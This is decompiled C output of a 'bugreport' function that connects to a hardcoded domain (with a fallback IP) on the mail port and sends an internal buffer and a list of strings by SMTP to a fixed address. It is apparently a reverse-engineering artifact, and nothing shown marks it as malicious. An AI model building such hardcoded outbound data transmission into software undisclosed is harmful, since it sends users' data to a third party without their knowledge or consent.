/* 0000d66c FUN_0000d66c */

undefined4 FUN_0000d66c(void)

{
  char *__s1;
  int *piVar1;
  int iVar2;
  FILE *pFVar3;
  int iVar4;
  ssize_t sVar5;
  char *pcVar6;
  void *__src;
  size_t sVar7;
  char *__s;
  uint __n;
  int iVar8;
  undefined4 *puVar9;
  undefined2 local_38;
  undefined2 local_36;
  in_addr aiStack_34 [4];
  
  iVar2 = FUN_0000ded8(DAT_0000dae0 /* "fspipsev.net" */,&local_38,0x10);
  if (iVar2 < 0) {
    local_38 = 2;
    inet_aton(DAT_0000dae4 /* "61.141.247.7" */,aiStack_34);
  }
  local_36 = 0x1900;
  iVar2 = FUN_0000df58(0xffffffff,&local_38,0x10);
  if (iVar2 < 0) {
    pFVar3 = (FILE *)*DAT_0000dae8;
    pcVar6 = DAT_0000daec /* "bugreport: E%.03d cannot connect to server!\n" */;
  }
  else {
    iVar4 = FUN_0000d5cc(iVar2,0x50);
    pcVar6 = DAT_0000daf4;
    if (iVar4 < 0) {
      pFVar3 = (FILE *)*DAT_0000dae8;
      pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
    }
    else {
      DAT_0000daf4[iVar4] = '\0';
      iVar4 = strncmp(pcVar6,DAT_0000daf8 /* "220" */,3);
      if (iVar4 != 0) {
        pFVar3 = (FILE *)*DAT_0000dae8;
        goto LAB_0000daa4;
      }
      sVar5 = write(iVar2,DAT_0000db00 /* "HELO fspipsev.net\r\n" */,0x13);
      if (sVar5 < 0) {
        pFVar3 = (FILE *)*DAT_0000dae8;
        pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
      }
      else {
        iVar4 = FUN_0000d5cc(iVar2,0x61);
        if (iVar4 < 0) {
          pFVar3 = (FILE *)*DAT_0000dae8;
          pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
        }
        else {
          pcVar6[iVar4] = '\0';
          iVar4 = strncmp(pcVar6,DAT_0000db04 /* "250" */,3);
          if (iVar4 != 0) {
            pFVar3 = (FILE *)*DAT_0000dae8;
            goto LAB_0000daa4;
          }
          sVar5 = write(iVar2,DAT_0000db08 /* "MAIL FROM:<bug@fspipsev.net>\r\n" */,0x1e);
          if (sVar5 < 0) {
            pFVar3 = (FILE *)*DAT_0000dae8;
            pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
          }
          else {
            iVar4 = FUN_0000d5cc(iVar2,0x72);
            if (iVar4 < 0) {
              pFVar3 = (FILE *)*DAT_0000dae8;
              pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
            }
            else {
              pcVar6[iVar4] = '\0';
              iVar4 = strncmp(pcVar6,DAT_0000db04 /* "250" */,3);
              if (iVar4 != 0) {
                pFVar3 = (FILE *)*DAT_0000dae8;
                goto LAB_0000daa4;
              }
              sVar5 = write(iVar2,DAT_0000db0c /* "RCPT TO:<bug@fspipsev.net>\r\n" */,0x1c);
              if (sVar5 < 0) {
                pFVar3 = (FILE *)*DAT_0000dae8;
                pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
              }
              else {
                iVar4 = FUN_0000d5cc(iVar2,0x83);
                pcVar6 = DAT_0000daf4;
                if (iVar4 < 0) {
                  pFVar3 = (FILE *)*DAT_0000dae8;
                  pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
                }
                else {
                  DAT_0000daf4[iVar4] = '\0';
                  iVar4 = strncmp(pcVar6,DAT_0000db04 /* "250" */,3);
                  if (iVar4 != 0) {
                    pFVar3 = (FILE *)*DAT_0000dae8;
                    goto LAB_0000daa4;
                  }
                  sVar5 = write(iVar2,DAT_0000db10 /* "DATA\r\n" */,6);
                  if (sVar5 < 0) {
                    pFVar3 = (FILE *)*DAT_0000dae8;
                    pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
                  }
                  else {
                    iVar4 = FUN_0000d5cc(iVar2,0x94);
                    if (iVar4 < 0) {
                      pFVar3 = (FILE *)*DAT_0000dae8;
                      pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
                    }
                    else {
                      pcVar6[iVar4] = '\0';
                      iVar4 = strncmp(pcVar6,DAT_0000db14 /* "354" */,3);
                      if (iVar4 != 0) {
                        pFVar3 = (FILE *)*DAT_0000dae8;
LAB_0000daa4:
                        fprintf(pFVar3,DAT_0000dafc /* "bugreport: E%.03d: server error: %s\n" */);
                        return 0xffffffff;
                      }
                      __n = *(uint *)(DAT_0000db18 + 8);
                      __src = (void *)(DAT_0000db18 + 0xc);
                      if (__n < 0x1001) {
                        memcpy(pcVar6,__src,__n);
                      }
                      else {
                        sVar7 = (~(__n - 0x1000) & 0xfff) + 1;
                        *(uint *)(DAT_0000db18 + 8) = __n - 0x1000;
                        memcpy(pcVar6,(void *)((int)__src + (__n & 0xfff)),sVar7);
                        memcpy(pcVar6 + sVar7,__src,0x1000 - sVar7);
                        __n = 0x1000;
                      }
                      pcVar6 = DAT_0000daf4;
                      DAT_0000daf4[__n] = '\n';
                      pcVar6[__n + 1] = '\n';
                      piVar1 = DAT_0000db1c;
                      iVar4 = 0;
                      iVar8 = __n + 2;
                      while( true ) {
                        __s1 = DAT_0000daf4;
                        __s = *(char **)(*piVar1 + iVar4);
                        puVar9 = (undefined4 *)(*piVar1 + iVar4);
                        iVar4 = iVar4 + 4;
                        if (__s == (char *)0x0) break;
                        sVar7 = strlen(__s);
                        memcpy(pcVar6 + iVar8,__s,sVar7);
                        sVar7 = strlen((char *)*puVar9);
                        pcVar6[sVar7 + iVar8] = '\n';
                        iVar8 = sVar7 + iVar8 + 1;
                      }
                      DAT_0000daf4[iVar8] = '\n';
                      puVar9 = DAT_0000dae8;
                      __s1[iVar8 + 1] = '\n';
                      memcpy(__s1 + iVar8 + 2,DAT_0000db20 /* ".\r\n" */,3);
                      fwrite(__s1,iVar8 + 5U,1,(FILE *)*puVar9);
                      sVar5 = write(iVar2,__s1,iVar8 + 5U);
                      if (sVar5 < 0) {
                        pFVar3 = (FILE *)*puVar9;
                        pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
                      }
                      else {
                        iVar4 = FUN_0000d5cc(iVar2,0xc1);
                        if (-1 < iVar4) {
                          __s1[iVar4] = '\0';
                          iVar4 = strncmp(__s1,DAT_0000db04 /* "250" */,3);
                          if (iVar4 == 0) {
                            write(iVar2,DAT_0000db24 /* "QUIT\r\n" */,7);
                            FUN_0000d5cc(iVar2,0xcd);
                            close(iVar2);
                            return 0;
                          }
                          pFVar3 = (FILE *)*puVar9;
                          goto LAB_0000daa4;
                        }
                        pFVar3 = (FILE *)*puVar9;
                        pcVar6 = DAT_0000daf0 /* "bugreport: E%.03d: connection error\n" */;
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  fprintf(pFVar3,pcVar6);
  return 0xffffffff;
}


